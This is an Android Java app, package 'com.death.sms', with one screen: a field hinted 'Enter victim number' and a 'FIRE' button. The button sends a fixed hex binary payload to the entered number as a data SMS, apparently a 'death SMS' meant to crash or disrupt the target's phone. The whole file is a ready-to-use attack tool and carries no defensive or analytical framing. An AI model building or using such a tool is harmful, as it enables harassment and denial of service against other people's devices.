package com.death.sms;

import android.app.Activity;
import android.os.Bundle;
import android.widget.LinearLayout;
import android.widget.EditText;
import android.widget.Button;
import android.view.View;
import android.telephony.SmsManager;
import android.telephony.PhoneNumberUtils;

public class MainActivity extends Activity {
    private EditText numberField;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        setContentView(layout);

        numberField = new EditText(this);
        numberField.setHint("Enter victim number");
        layout.addView(numberField);

        Button btn = new Button(this);
        btn.setText("FIRE");
        btn.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                String number = PhoneNumberUtils.stripSeparators(numberField.getText().toString());
                byte[] payload = hexToBytes("0106888080800000BE");
                SmsManager sms = SmsManager.getDefault();
                sms.sendDataMessage(number, null, (short)0, payload, null, null);
            }
        });
        layout.addView(btn);
    }

    private byte[] hexToBytes(String s) {
        s = s.replace(" ", "");
        int len = s.length();
        byte[] data = new byte[len / 2];
        for (int i = 0; i < len; i += 2) {
            data[i / 2] = (byte) ((Character.digit(s.charAt(i), 16) << 4)
                                 + Character.digit(s.charAt(i+1), 16));
        }
        return data;
    }
             }
